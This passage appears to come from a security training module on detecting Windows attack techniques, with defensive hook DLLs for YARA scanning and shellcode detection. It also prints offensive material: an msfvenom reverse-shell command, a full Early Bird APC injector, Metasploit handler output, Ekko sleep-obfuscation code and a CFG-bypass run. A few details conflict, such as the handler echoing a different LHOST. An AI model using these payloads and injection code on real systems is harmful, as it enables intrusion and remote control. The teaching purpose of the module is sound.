    OutputDebugStringA("[+] StartYara called\n");
    const char* rulesPath = customRulesPath ? customRulesPath : "C:\\Low-Level-Detectability\\protections-artifacts\\rules";
    return InitYara(rulesPath);
}
```

Under the hood, `yaradll` utilizes the following functions from the YARA C API. Take time to examine how these are implemented within the Visual Studio solution for `yaradll`.


| Function                     | Purpose                                                                                           |
|------------------------------|---------------------------------------------------------------------------------------------------|
| [`yr_initialize`](https://yara.readthedocs.io/en/stable/capi.html#c.yr_initialize)            | Initializes the YARA library, allocating necessary resources and setting up internal structures. |
| [`yr_compiler_create`](https://yara.readthedocs.io/en/stable/capi.html#yr-compiler-create)       | Creates a new YARA compiler instance for compiling rules. |
| [`yr_compiler_add_file`]((https://yara.readthedocs.io/en/stable/capi.html#c.yr_compiler_add_file))     | Adds a file containing YARA rules to the compiler for processing. |
| [`yr_compiler_destroy`](https://yara.readthedocs.io/en/stable/capi.html#c.yr_compiler_destroy)      | Destroys a YARA compiler instance, freeing associated resources. |
| [`yr_rules_destroy`](https://yara.readthedocs.io/en/stable/capi.html#c.yr_rules_destroy)        | Destroys a set of compiled YARA rules, releasing allocated memory.  |
| [`yr_scanner_destroy`](https://yara.readthedocs.io/en/stable/capi.html#c.yr_scanner_destroy)       | Destroys a YARA scanner instance, freeing resources associated with scanning operations. |
| [`yr_rules_scan_mem`](https://yara.readthedocs.io/en/stable/capi.html#c.yr_rules_scan_mem)        | Scans an in-memory buffer using a set of compiled YARA rules, invoking a callback for each match. |


The DLL also includes the callback function `yr_callback_function_byte_stream`, which is triggered each time a buffer is scanned. When a specific YARA rule matches, it outputs detailed information about the rule via `OutputDebugStringA`, making it visible in `DebugView++`.

```cpp
int yr_callback_function_byte_stream(
    YR_SCAN_CONTEXT* context,
    int message,
    void* message_data,
    void* user_data)
{
    if (message == CALLBACK_MSG_RULE_MATCHING) {
        YR_RULE* rule = (YR_RULE*)message_data;

        time_t now = time(nullptr);
        struct tm timeinfo;
        localtime_s(&timeinfo, &now);
        char time_buf[80];
        strftime(time_buf, sizeof(time_buf), "%Y-%m-%d %H:%M:%S", &timeinfo);

        std::ostringstream oss;
        oss << "=================== YARA Rule Match ==================\n";
        oss << "Timestamp: " << time_buf << "\n";
        oss << "Rule: " << rule->identifier << "\n";
        oss << "Namespace: " << rule->ns->name << "\n";

        YR_META* meta;
        yr_rule_metas_foreach(rule, meta) {
            if (meta->type == META_TYPE_STRING && meta->string != nullptr) {
                std::string identifier = meta->identifier;
                std::string value = meta->string;

                if (identifier == "description") {
                    oss << "Description: " << value << "\n";
            <SNIP>

        std::string log_msg = oss.str();
        OutputDebugStringA(log_msg.c_str()); // Sending data to the debugger
    }

    return CALLBACK_CONTINUE;
}
```

Let's now explore how to combine YARA analysis with the interception of low-level syscall functions within the `Ntdll.dll` layer.

---

## Hooking NtWriteFile for File Download Analysis

In the following example, our goal is to monitor downloaded files. Whenever a download occurs, whether through a tool like `wget` or a browser, the `NtWriteFile` system call is always invoked. This system call writes a buffer to a file, so by intercepting it, we can analyze the sequence of buffers being written to detect any malicious download activity.

Our injector, `InjectDll.exe`, includes the `/yara` option. When this option is used, the injector first injects `yaradll.dll` along with its dependencies before injecting the DLL specified by `/dllpath`.

First, we define the prototype of [`NtWriteFile`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntwritefile) and create a pointer of this prototype type. We do the same for the prototype of `ScanMemoryBuffer`.

```cpp
typedef NTSTATUS(NTAPI* PNtWriteFile)(
    HANDLE FileHandle,
    HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine,
    PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID Buffer,
    ULONG Length,
    PLARGE_INTEGER ByteOffset,
    PULONG Key
    );

PNtWriteFile OriginalNtWriteFile = nullptr;
HMODULE hYaraDll = nullptr;

typedef BOOL(*YaraScanBufferFn)(const unsigned char*, size_t);
YaraScanBufferFn ScanMemoryBuffer = nullptr;
```

Next, we define the body of the hook function, which is straightforward: it simply calls `ScanMemoryBuffer` using the parameters from the intercepted function:

```cpp
NTSTATUS NTAPI HookedNtWriteFile(
    HANDLE FileHandle,
    HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine,
    PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID Buffer, 
    ULONG Length,
    PLARGE_INTEGER ByteOffset,
    PULONG Key)
{
    if (Buffer && Length > 0 && ScanMemoryBuffer) {

        ScanMemoryBuffer((const unsigned char*)(Buffer), Length);
    
    }

    return OriginalNtWriteFile(
        FileHandle,
        Event,
        ApcRoutine,
        ApcContext,
        IoStatusBlock,
        Buffer,
        Length,
        ByteOffset,
        Key
    );
}
```

In the `InstallHook` function, the addresses of `NtWriteFile` and `ScanMemoryBuffer` are resolved from their respective modules using `GetProcAddress`. Note that the DLL assumes `yaradll.dll` is already loaded when it initializes. A `RemoveHook` function is also defined to properly remove the hooks when the DLL is unloaded.

```cpp
BOOL InstallHook()
{
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        return FALSE;
    }

    OriginalNtWriteFile = (PNtWriteFile)GetProcAddress(hNtdll, "NtWriteFile");
    if (!OriginalNtWriteFile) {
        return FALSE;
    }

    HMODULE hYara = GetModuleHandleA("yaradll.dll");
    if (!hYara) {
        return FALSE;
    }

    ScanMemoryBuffer = (YaraScanBufferFn)GetProcAddress(hYara, "ScanMemoryBuffer");
    if (!ScanMemoryBuffer) {
        return FALSE;
    }

    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());
    DetourAttach(&(PVOID&)OriginalNtWriteFile, HookedNtWriteFile);
    NTSTATUS status = DetourTransactionCommit();

    if (status != NO_ERROR) {
        FreeLibrary(hYaraDll);
        return FALSE;
    }

    return TRUE;
}

BOOL RemoveHook()
{
    if (OriginalNtWriteFile) {
        DetourTransactionBegin();
        DetourUpdateThread(GetCurrentThread());
        DetourDetach(&(PVOID&)OriginalNtWriteFile, HookedNtWriteFile);
        DetourTransactionCommit();
    }

    if (hYaraDll) {
        FreeLibrary(hYaraDll);
    }

    return TRUE;
}
```

The `DllMain` function's main responsibility here is to perform initialization when the DLL is loaded, specifically by calling `InstallHook` during `DLL_PROCESS_ATTACH`. The use of `DisableThreadLibraryCalls` prevents the DLL from receiving thread attach/detach notifications, which reduces overhead and avoids potential complications related to thread-specific initialization or cleanup inside `DllMain`.

```cpp
BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
        DisableThreadLibraryCalls(hModule);
        InstallHook();
        break;

    case DLL_PROCESS_DETACH:
        RemoveHook();
        break;

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
        break;
    }
    return TRUE;
}
```

Once the DLL is compiled, we will start a `powershell.exe` process. `InjectDll.exe` allows for injecting a DLL into a running process using the `/run` and `/pid` options. Here, we use it to inject the DLL into the same PowerShell process that launched the command:

```powershell
C:\> InjectDll.exe /run /pid $pid /dllpath C:\Low-Level-Detectability\Compiled\NtHook.dll /yara
```

Since `yaradll.dll` is injected before `NtHook.dll`, `DebugView++` displays all the YARA rules that have been loaded and compiled by the DLL:

![Command Prompt and PowerShell windows. Command Prompt logs successful DLL injections into process 10636. DebugView++ shows Yara rules being loaded and added for powershell.exe.](images/module-311-027.png)

Now that the `NtHook.dll` is also injected and loaded, we attempt to retrieve a malicious executable detected by a YARA rule. To do this, we use `wget` in PowerShell to download [`Mimikatz.exe`](https://github.com/ParrotSec/mimikatz/blob/master/x64/mimikatz.exe).

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Note that <code>Mimikatz.exe</code> must first be retrieved from PwnBox, then transferred to the module's target machine by downloading it with <code>wget</code> from the <code>powershell.exe</code> in order to trigger <code>NtWriteFile</code>.</p>
    </div>
</div>

```shell
wget https://github.com/ParrotSec/mimikatz/raw/refs/heads/master/x64/mimikatz.exe -O Mimikatz.exe

sudo python -m http.server 4444
```

The hook immediately detects `Mimikatz.exe` by analyzing the parameters of `NtWriteFile` using YARA. `DebugView++` displays all relevant details related to the YARA rules involved in identifying the suspicious patterns within the downloaded buffers:

![PowerShell window showing DLL injection and wget command. DebugView++ logs YARA rule match for powershell.exe, detailing scan context, timestamp, and threat name "Windows.Hacktool.Mimikatz."](images/module-311-028.png)

```text
=================== YARA Rule Match ==================
Timestamp: 2025-07-31 18:26:18
Rule: Windows_Hacktool_Mimikatz_1388212a
Namespace: default
Author: Elastic Security
Rule ID: 1388212a-2146-4565-b93d-4555a110364f
Fingerprint: dbbdc492c07e3b95d677044751ee4365ec39244e300db9047ac224029dfe6ab7
creation_date: 2021-04-13
last_modified: 2021-08-23
threat_name: Windows.Hacktool.Mimikatz
reference_sample: 66b4a0681cae02c302a9b6f1d611ac2df8c519d6024abdb506b4b166b93f636a
severity: 100
arch_context: x86
scan_context: file, memory
license: Elastic License v2
os: windows
=================== YARA Rule Match ==================
Timestamp: 2025-07-31 18:26:18
Rule: Windows_Hacktool_Mimikatz_1388212a
Namespace: default
Author: Elastic Security
Rule ID: 1388212a-2146-4565-b93d-4555a110364f
Fingerprint: dbbdc492c07e3b95d677044751ee4365ec39244e300db9047ac224029dfe6ab7
creation_date: 2021-04-13
last_modified: 2021-08-23
threat_name: Windows.Hacktool.Mimikatz
reference_sample: 66b4a0681cae02c302a9b6f1d611ac2df8c519d6024abdb506b4b166b93f636a
severity: 100
arch_context: x86
scan_context: file, memory
license: Elastic License v2
os: windows
```


# Detection Opportunity: Injection via APCs (T1055.004)

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **ApcWin32Detect**: `C:\Low-Level-Detectability\Compiled\ApcWin32Detect.dll`
- **ApcQueueInject**: `C:\Low-Level-Detectability\Compiled\ApcQueueInject.dll`

---

The following example uses a well-known shellcode injection technique called [Early Bird APC Queue](https://www.ired.team/offensive-security/code-injection-process-injection/early-bird-apc-queue-code-injection) Injection. It starts by creating a legitimate process in a suspended state, meaning its threads are not yet running. The shellcode is then decrypted and written into the process's memory using an API like `WriteProcessMemory`. An APC is queued to the main thread, pointing to the shellcode's address. When [`ResumeThread`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-resumethread) is called, the thread executes the queued APC, effectively running the shellcode.

Let's generate a simple XOR-encrypted x64 Windows reverse TCP shellcode with `msfvenom`. The decryption key will be `d3cr1pti0nk3y`:

```shell
msfvenom -p windows/x64/shell_reverse_tcp -a x64 --platform windows LHOST=10.10.15.19 LPORT=4444 -f c --encrypt xor --encrypt-key d3cr1pti0nk3y -e generic/none
```

The shellcode content is then copied into the variable `buf`:

```cpp
#include <stdio.h>
#include <Windows.h>
#include <iostream>

void xorDecrypt(unsigned char* data, int length, const std::string& key) {
	int keyLength = key.length();
	for (int i = 0; i < length; i++) {
		data[i] = data[i] ^ key[i % keyLength];
	}
}

int main() {

	unsigned char buf[] =
		"\x98\x7b\xe0\x96\xc1\x98\xb4\x69\....";

	int bufLentgh = sizeof(buf) - 1;

	// Shellcode decryption
	xorDecrypt(buf, bufLentgh, "d3cr1pti0nk3y");

	SIZE_T payload_size = sizeof(buf);

	STARTUPINFOA startprocess = { 0 };
	PROCESS_INFORMATION processinfo = { 0 };
	PVOID remotebuffer = 0;
	DWORD oldprotection = NULL;

	// Creating a legitimate calc.exe process.
	char processPath[] = "C:\\Windows\\System32\\calc.exe";
	if (!CreateProcessA(processPath, NULL, NULL, NULL, false, CREATE_SUSPENDED, NULL, NULL, &startprocess, &processinfo)) {
		std::cout << "Failed to Create a New Process ! " << std::endl;;
		return 1;
	}

	// Obtaining handles to the target process and its primary thread.
	HANDLE hprocess = processinfo.hProcess;
	HANDLE hthread = processinfo.hThread;

	// Allocating sufficient memory in the remote process (calc.exe) to hold the shellcode.
	remotebuffer = VirtualAllocEx(hprocess, NULL, payload_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

	if (remotebuffer == NULL) {
		std::cout << "Failed to allocate the memory!" << std::endl;
		CloseHandle(hprocess);
		CloseHandle(hthread);
		return 1;
	}

	// Writing the shellcode into the allocated memory region in the remote process.
	if (!WriteProcessMemory(hprocess, remotebuffer, buf, payload_size, NULL)) {
		std::cout << "Failed to Write the memory!" << std::endl;
		CloseHandle(hprocess);
		CloseHandle(hthread);
		return 1;
	}

	// Setting execution permissions on the remote memory containing the shellcode.
	if (!VirtualProtectEx(hprocess, remotebuffer, payload_size, PAGE_EXECUTE_READ, &oldprotection)) {
		std::cout << "Failed to change the memory protection!" << std::endl;
		CloseHandle(hprocess);
		CloseHandle(hthread);
		return 1;
	}

	// Creating a new APC routine that points to the starting address of the remote shellcode.
	PTHREAD_START_ROUTINE apcRoutine = (PTHREAD_START_ROUTINE)remotebuffer;

	// The APC routine is queued to the main thread so it executes as soon as the thread is resumed.
	QueueUserAPC((PAPCFUNC)apcRoutine, hthread, NULL);

	ResumeThread(hthread);

	return 0;
}
```

After the shellcode is decrypted, loaded into the legitimate process's memory, and executed by the main thread, the Meterpreter session is successfully established on the victim's machine.

```shell
msf6 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp

msf6 exploit(multi/handler) > set LHOST 10.10.15.19
LHOST => 192.168.32.74

msf6 exploit(multi/handler) > set LPORT 4444
LPORT => 4444

msf6 exploit(multi/handler) > exploit

[*] Started reverse TCP handler on 10.10.15.19:4444
[*] Command shell session 1 opened (10.10.15.19:4444 -> 192.168.32.1:4283) at 2024-03-17 14:30:18 +0100

Shell Banner:
Microsoft Windows [version 10.0.22631.3296]
(c) Microsoft Corporation. All rights reserved.

C:\>
```

From a `defensive` point of view, we must not let the program perform its sequence of operations to inject the shellcode into the remote process. If we look closely, there are several interesting points in the program's method of operation.

1. The program uses the `WriteProcessMemory` function to alter the memory of the suspended `calc.exe` process. The function takes four parameters, including the `address of the shellcode once decrypted`.

2. The program uses `VirtualAllocEx` to change the remote process memory protection twice: first to `READWRITE` to write the shellcode, then back to the original setting. This avoids suspicion that could be triggered by setting it to `PAGE_READWRITE_EXECUTE`.

Intercepting these functions and examining their parameters can indicate shellcode injection, but how can we be sure a byte sequence in the buffer is actually shellcode without the source code?

Metasploit's shellcodes are position-independent, meaning they can execute from any location within a process's memory. They `locate` and `resolve` the required functions addresses within the process's initially loaded DLLs and then load any additional DLLs as needed. This independence is crucial for shellcodes in general, not just msfvenom ones. But how is this achieved?

We have already discussed runtime structures, particularly the `Process Environment Block (PEB)`. The PEB is a key structure that holds various details about the entire process, including a pointer to the `PEB_LDR_DATA` structure.

An msfvenom-generated shellcode does the following: 

1. It accesses the Process Environment Block (PEB) at offset `0x60` in the `GS` [segment register](https://0xinfection.github.io/reversing/pages/part-11-segment-registers.html). On 64-bit systems, the PEB is located at this offset within the `GS` segment, while on 32-bit systems, it is found at offset `0x30` within the `FS` segment.

2. The shellcode accesses the `PEB_LDR_DATA` structure located at offset `0x18` within the PEB structure (`PEB+0x18`). This can be verified in WinDbg.

3. The shellcode then accesses the doubly linked list `InMemoryOrderModuleList`, which holds the modules loaded in process memory. Each element points to an `LDR_DATA_TABLE_ENTRY` structure representing a DLL. This list is at offset `0x20` in `LDR_DATA_TABLE_ENTRY`.

4. The shellcode iterates through `InMemoryOrderModuleList` to find Kernel32.dll, typically the third module loaded after the main module and Ntdll.dll. It retrieves addresses of exported functions like `GetProcAddress` to resolve other function addresses by name. Using `GetProcAddress`, it resolves `LoadLibraryA` to load additional DLLs such as `Ws2_32.dll`, which provides networking support to connect with the meterpreter.

The WinDbg disassembly view of a shellcode memory dump confirms this by allowing us to see the shellcode instructions:

![Disassembly view showing shellcode accessing the PEB at offset 0x60 of the GS segment. Highlights instructions for finding PEB_LDR_DATA and iterating over InMemoryOrderModuleList to resolve DLLs dynamically.](images/module-311-029.png)

Analyzing the Metasploit shellcode revealed an opcode pattern that identifies malicious payloads, allowing for detection of this byte sequence in memory operations. From the picture above, the identified opcodes are as follows:

```text
48 31 d2 65 48 8b 52 60 48 8b 52 18 48 8b 52 20 48 8b 72 50 48 0f b7 4a 4a
```

Our goal is to create a DLL that will be injected into the process to intercept calls to `WriteProcessMemory` and verify if any of the passed addresses point to the malicious payload.

According to the Win32 API documentation, the prototype of [`WriteProcessMemory`](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory) is the following:

```cpp
BOOL WriteProcessMemory(
  [in]  HANDLE  hProcess,
  [in]  LPVOID  lpBaseAddress,
  [in]  LPCVOID lpBuffer,
  [in]  SIZE_T  nSize,
  [out] SIZE_T  *lpNumberOfBytesWritten
);
```

Here, the parameter of interest is `lpBuffer`, which points to the buffer to be written into memory. By analyzing this buffer before the kernel handles the request, we can inspect it to determine whether it contains the malicious pattern.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>ApcWin32Detect</code> project in the Visual Studio <code>Defensive-Artifacts</code> solution contains all the code demonstrated here. The compiled DLL is located at <code>C:\Low-Level-Detectability\Compiled\ApcWin32Detect.dll</code>.</p>
    </div>
</div>

```cpp
#include <Windows.h>
#include <detours/detours.h>
#include <iostream>

#pragma comment(lib, "detours.lib")

// msfvenom shellcode pattern we previously identified
BYTE msfShellcodePattern[] = {
    0x48, 0x31, 0xd2, 0x65, 0x48, 0x8b, 0x52, 0x60,
    0x48, 0x8b, 0x52, 0x18, 0x48, 0x8b, 0x52, 0x20,
    0x48, 0x8b, 0x72, 0x50, 0x48, 0x0f, 0xb7, 0x4a,
    0x4a
};

// WriteProcessMemory prototype
typedef BOOL(WINAPI* WriteProcessMemory_t)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);

WriteProcessMemory_t OriginalWriteProcessMemory = WriteProcessMemory;

// Function to search for a pattern within a byte array
bool searchForOccurrenceInByteArray(BYTE* array, int arraySize, BYTE* hexString, int hexStringSize) {
    for (int i = 0; i <= arraySize - hexStringSize; i++) {
        bool match = true;
        for (int j = 0; j < hexStringSize; j++) {
            if (array[i + j] != hexString[j]) {
                match = false;
                break;
            }
        }
        if (match) {
            return true;
        }
    }
    return false;
}

__declspec(dllexport) BOOL hookedWriteProcessMemory(
    HANDLE hProcess,
    LPVOID lpBaseAddress,
    LPCVOID lpBuffer,
    SIZE_T nSize,
    SIZE_T* lpNumberOfBytesWritten)
{

    if (searchForOccurrenceInByteArray((BYTE*)lpBuffer, nSize, msfShellcodePattern, sizeof(msfShellcodePattern))) {
        
        char debugMsg[512];
        snprintf(debugMsg, sizeof(debugMsg),
            "[ALERT] Detected msfvenom shellcode pattern!\n"
            "Process Handle: %p\n"
            "Base Address:   %p\n"
            "Buffer Address: %p\n"
            "Size:           %zu\n",
            hProcess, lpBaseAddress, lpBuffer, nSize);

        OutputDebugStringA(debugMsg);
    }

    return OriginalWriteProcessMemory(hProcess, lpBaseAddress, lpBuffer, nSize, lpNumberOfBytesWritten);
}

BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:

        // Detouring WriteProcessMemory
        DetourRestoreAfterWith();
        DetourTransactionBegin();
        DetourUpdateThread(GetCurrentThread());
        DetourAttach(&(PVOID&)OriginalWriteProcessMemory, hookedWriteProcessMemory);
        DetourTransactionCommit();
        break;

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
        break;

    case DLL_PROCESS_DETACH:

        // Restoring WriteProcessMemory
        DetourTransactionBegin();
        DetourUpdateThread(GetCurrentThread());
        DetourDetach(&(PVOID&)OriginalWriteProcessMemory, hookedWriteProcessMemory);
        DetourTransactionCommit();

        break;
    }
    return TRUE;
}
```


The DLL is now ready. It can be injected into the remote process using `InjectDll.exe`. We specify to `InjectDll.exe` that we want to create a process and inject the DLL at process creation time. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><code>InjectDll.exe</code> is included in the environment variable path, allowing it to be run from any location in the directory tree.</p>
    </div>
</div>

```shell
C:\Users\Administrator>injectdll /create /path C:\Low-Level-Detectability\Malicious-Artifacts\x64\Release\ApcQueueInject.exe /dllpath C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\ApcWin32Detect.dll
[+] Created process with new console (PID: 5956)
[*] Injecting main DLL...
[+] DLL successfully loaded
[+] DLL injected successfully
```

The decrypted msfvenom-generated shellcode is indeed detected among the `WriteProcessMemory` parameters once the shellcode injector is created and launched

![Command Prompt shows DLL injection into ApcQueueInject.exe. DebugView++ logs an alert for detected msfvenom shellcode pattern, with details like process handle, base address, and buffer address.](images/module-311-030.png)


# Unveiling Sleep Obfuscation

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **DefensiveDll Visual Studio Project**: `C:\Low-Level-Detectability\Compiled\DefensiveDll.dll`
- **DefensiveDll.dll**: `C:\Low-Level-Detectability\Compiled\DefensiveDll.dll`
- **Ekko_CFG_Bypass**: `C:\Low-Level-Detectability\Compiled\Ekko_CFG_Bypass.exe`
- **FindMe.exe**: `C:\Low-Level-Detectability\Challenges\FindMe.exe`

---

[Ekko](https://github.com/Cracked5pider/Ekko) (developed by @C5pider) is a sleep obfuscation technique. It leverages the Windows [`CreateTimerQueueTimer`](https://learn.microsoft.com/en-us/windows/win32/api/threadpoollegacyapiset/nf-threadpoollegacyapiset-createtimerqueuetimer) API to schedule callbacks that perform operations such as memory protection changes, encryption, decryption, and delays, all while the payload remains in a non-executable state. This approach aims to evade detection by security solutions that monitor for suspicious memory allocations or execution patterns.

```cpp
BOOL CreateTimerQueueTimer(
  [out]          PHANDLE             phNewTimer,
  [in, optional] HANDLE              TimerQueue,
  [in]           WAITORTIMERCALLBACK Callback,
  [in, optional] PVOID               Parameter,
  [in]           DWORD               DueTime,
  [in]           DWORD               Period,
  [in]           ULONG               Flags
);
```

The core of Ekko's functionality involves setting up a series of timers that execute specific tasks in a controlled sequence. Each timer is configured to call [NtContinue](https://ntdoc.m417z.com/ntcontinue) with a prepared [`CONTEXT`](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-context) structure, which dictates the CPU register state upon execution. 

Each block here individually prepares the CPU registers and stack pointer to simulate calling specific functions with given parameters, i.e., changing memory protection with `VirtualProtect`, encrypting and decrypting memory via `SystemFunction032`, introducing a delay with `WaitForSingleObject`, and signaling an event with `SetEvent`.

These prepared contexts are then scheduled as callbacks using `CreateTimerQueueTimer`. Each timer triggers the `NtContinue` function with one of these contexts after a set delay, effectively chaining the execution of these operations in a controlled, timed manner.

The way Ekko chains different contexts to trigger function calls in a ROP-like manner is demonstrated in [the project's GitHub repository](https://github.com/Cracked5pider/Ekko/blob/main/Src/Ekko.c).

```cpp
// VirtualProtect( ImageBase, ImageSize, PAGE_READWRITE, &OldProtect );
RopProtRW.Rsp -= 8;
RopProtRW.Rip = VirtualProtect;
RopProtRW.Rcx = ImageBase;
RopProtRW.Rdx = ImageSize;
RopProtRW.R8 = PAGE_READWRITE;
RopProtRW.R9 = &OldProtect;

// SystemFunction032( &Key, &Img );
RopMemEnc.Rsp -= 8;
RopMemEnc.Rip = SysFunc032;
RopMemEnc.Rcx = &Img;
RopMemEnc.Rdx = &Key;

// WaitForSingleObject( hTargetHdl, SleepTime );
RopDelay.Rsp -= 8;
RopDelay.Rip = WaitForSingleObject;
RopDelay.Rcx = NtCurrentProcess();
RopDelay.Rdx = SleepTime;

// SystemFunction032( &Key, &Img );
RopMemDec.Rsp -= 8;
RopMemDec.Rip = SysFunc032;
RopMemDec.Rcx = &Img;
RopMemDec.Rdx = &Key;

// VirtualProtect( ImageBase, ImageSize, PAGE_EXECUTE_READWRITE, &OldProtect );
RopProtRX.Rsp -= 8;
RopProtRX.Rip = VirtualProtect;
RopProtRX.Rcx = ImageBase;
RopProtRX.Rdx = ImageSize;
RopProtRX.R8 = PAGE_EXECUTE_READWRITE;
RopProtRX.R9 = &OldProtect;

// SetEvent( hEvent );
RopSetEvt.Rsp -= 8;
RopSetEvt.Rip = SetEvent;
RopSetEvt.Rcx = hEvent;

puts("[INFO] Queue timers");

CreateTimerQueueTimer(&hNewTimer, hTimerQueue, NtContinue, &RopProtRW, 100, 0, WT_EXECUTEINTIMERTHREAD);
CreateTimerQueueTimer(&hNewTimer, hTimerQueue, NtContinue, &RopMemEnc, 200, 0, WT_EXECUTEINTIMERTHREAD);
CreateTimerQueueTimer(&hNewTimer, hTimerQueue, NtContinue, &RopDelay, 300, 0, WT_EXECUTEINTIMERTHREAD);
CreateTimerQueueTimer(&hNewTimer, hTimerQueue, NtContinue, &RopMemDec, 400, 0, WT_EXECUTEINTIMERTHREAD);
CreateTimerQueueTimer(&hNewTimer, hTimerQueue, NtContinue, &RopProtRX, 500, 0, WT_EXECUTEINTIMERTHREAD);
CreateTimerQueueTimer(&hNewTimer, hTimerQueue, NtContinue, &RopSetEvt, 600, 0, WT_EXECUTEINTIMERTHREAD);
```

[Control Flow Guard (CFG)](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard) is a security feature in Windows that helps prevent [control-flow hijacking](https://www.geeksforgeeks.org/ethical-hacking/control-hijacking/) attacks by ensuring that indirect function calls only target `valid` and `expected` destinations. It works by creating a bitmap of allowable call targets at compile time and inserting runtime checks before each indirect call to verify that the destination is marked as valid. This mechanism is particularly effective against code-reuse techniques such as [Return-Oriented Programming (ROP)](https://en.wikipedia.org/wiki/Return-oriented_programming). 

In techniques like Ekko’s sleep-obfuscation, callbacks are scheduled to invoke `NtContinue` (via `CreateTimerQueueTimer`), which then applies a crafted `CONTEXT` containing register values like `RIP` pointing to functions such as `VirtualProtect`, `SystemFunction032`, etc. CFG enforcement only checks the indirect call target, which is `NtContinue`, not the eventual function pointers inside the `CONTEXT`.

So, in CFG-enabled processes, if `NtContinue` is not marked as a valid call target, attempts to indirectly call it (via the timer callback mechanism) will fail due to a CFG violation. To make Ekko work under CFG, PoCs such as [Ekko_CFG_Bypass](https://github.com/Crypt0s/Ekko_CFG_Bypass) (using `SetProcessValidCallTargets` or `NtSetInformationVirtualMemory`) explicitly mark `NtContinue` as CFG-valid, allowing the indirect call to succeed despite CFG’s protections.

```shell
C:\Low-Level-Detectability\Compiled> Ekko_CFG_Bypass.exe

[*] Ekko Sleep Obfuscation by C5pider

[+] Allowing NtContinue to be called...
[+] Calling NtSetInformationVirtualMemory...
[+] Success! You may NtContinue.
[+] Starting Ekko...

[INFO] Queue timers
[INFO] Wait for hEvent
[INFO] Finished waiting for event
[INFO] Queue timers
[INFO] Wait for hEvent
[INFO] Finished waiting for event
[INFO] Queue timers
[INFO] Wait for hEvent
```

Inspecting Ekko’s call stack reveals no details about the functions it chains together, making it `ineffective to rely on the call stack` to determine which functions are invoked by this evasive artifact.

![Command Prompt shows Ekko_CFG_Bypass.exe logging events like "Queue timers" and "Wait for hEvent." Process properties window displays threads, with a stack trace highlighting ntdll.dll and KernelBase.dll functions.](images/module-311-031.png)

We must therefore rely on something else, specifically the `NtContinue` function, which Ekko uses as a callback in `CreateTimerQueueTimer` to trigger the continuation of the thread with a crafted context. It is the `ContextRecord` argument of `NtContinue` that holds the specified thread context, with the `RIP` register containing the address of the function to invoke. 

We will simply hook this function to capture the context it applies to the thread and resolve the `RIP` value to a symbol in order to obtain the exact name of the function.

---

## Defensive DLL Perspective

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Visual Studio project <code>DefensiveDll</code> contains all the code demonstrated here.</p>
    </div>
</div>

This code defines a function pointer type named `PNtContinue` that matches the signature of the Windows system call [`NtContinue`](https://malapi.io/winapi/NtContinue), which takes a pointer to a `CONTEXT` structure and a `BOOLEAN` flag.

```cpp
typedef NTSTATUS(NTAPI* PNtContinue)(
    PCONTEXT ContextRecord,
    BOOLEAN TestAlert
    );

PNtContinue OriginalNtContinue = nullptr;
```

`InitializeSymbols` uses [`SymSetOptions`](https://learn.microsoft.com/en-us/windows/win32/api/dbghelp/nf-dbghelp-symsetoptions) and [`SymInitialize`](https://learn.microsoft.com/en-us/windows/win32/api/dbghelp/nf-dbghelp-syminitialize) to prepare the process for symbol resolution by configuring options that enhance symbol clarity and loading behavior. It initializes the symbol handler, enabling the program to translate memory addresses into readable function names and line numbers. This setup is essential for debugging and logging, particularly for resolving and displaying meaningful symbol information later using [SymFromAddr](https://learn.microsoft.com/en-us/windows/win32/api/dbghelp/nf-dbghelp-symfromaddr).

```cpp
void InitializeSymbols()
{
    HANDLE hProcess = GetCurrentProcess();

    SymSetOptions(SYMOPT_UNDNAME | SYMOPT_DEFERRED_LOADS | SYMOPT_LOAD_LINES);

    if (!SymInitialize(hProcess, NULL, TRUE))
    {
        DWORD error = GetLastError();
        char msg[256];
        snprintf(msg, sizeof(msg), "SymInitialize failed with error %lu\n", error);
        OutputDebugStringA(msg);
    }
    else
    {
        OutputDebugStringA("SymInitialize succeeded\n");
    }
}
```

